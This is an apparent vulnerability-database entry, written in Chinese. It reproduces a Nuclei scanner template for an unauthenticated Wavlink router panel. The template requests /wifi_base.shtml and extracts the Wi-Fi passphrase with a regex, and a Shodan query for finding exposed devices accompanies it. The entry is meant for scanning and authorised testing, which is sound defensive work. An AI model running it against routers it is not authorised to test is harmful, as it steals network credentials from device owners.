---
title: 'unauth-wavink-panel: Wavlink Panel - Unauthenticated Access'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Wavlink Panel
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/unauth-wavink-panel.yaml
biupoc_url: https://poc.biu.life/ti/YuqVJI1UrpLqihrNYgn2Tozag_Jq3Q6FN8TSLEPudaUaSPZCTKf8Vh0ub7dpOcJD5l7Gvmui4caRAVElZ7t2RPeINGkIzooLbosKfg
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfigurations/unauth-wavink-panel.yaml
- https://s4e.io/tools/wavlink-panel-unauthenticated-access-scanner
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.0.2
- https://www.scribd.com/document/750003702/nykaa
- https://github.com/projectdiscovery/nuclei-templates/commits?after=b2d6f3dd43cfe79b16953602405b3f1f8f1daee2+34
---

# unauth-wavink-panel: Wavlink Panel - Unauthenticated Access

> 数据来源：[BiuPoC](https://poc.biu.life/ti/YuqVJI1UrpLqihrNYgn2Tozag_Jq3Q6FN8TSLEPudaUaSPZCTKf8Vh0ub7dpOcJD5l7Gvmui4caRAVElZ7t2RPeINGkIzooLbosKfg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Wavlink Panel
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Wavlink Panel was able to be accessed with no authentication requirements in place.

## PoC

```yaml
id: unauth-wavink-panel

info:
  name: Wavlink Panel - Unauthenticated Access
  author: princechaddha
  severity: high
  description: Wavlink Panel was able to be accessed with no authentication requirements in place.
  metadata:
    verified: true
    max-request: 1
    shodan-query: http.title:"Wi-Fi APP Login"
  tags: exposure,wavlink,unauth,misconfig,router,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/wifi_base.shtml"

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "<title>APP</title>"

      - type: regex
        part: body
        regex:
          - 'var passphraseKey12="(.*)";'

      - type: word
        part: body
        negative: true
        words:
          - 'var passphraseKey12="";'

      - type: status
        status:
          - 200

    extractors:
      - type: regex
        part: body
        group: 1
        regex:
          - 'var passphraseKey12="(.*)";'
# digest: 490a0046304402202531afad3f3174b3090147ea3c6993a0c5a71939380d670e7d82ec9b0d75736702203199402b189d6b242b2bccc09bf83a8fd402404ea45cebde27d113c41deb37c7:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_unauth-wavink-panel-wavlink-panel-unauthenticated-access.yaml`](../../pocs/2025/2025_unauth-wavink-panel-wavlink-panel-unauthenticated-access.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/unauth-wavink-panel.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfigurations/unauth-wavink-panel.yaml
- https://s4e.io/tools/wavlink-panel-unauthenticated-access-scanner
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.0.2
- https://www.scribd.com/document/750003702/nykaa
- https://github.com/projectdiscovery/nuclei-templates/commits?after=b2d6f3dd43cfe79b16953602405b3f1f8f1daee2+34
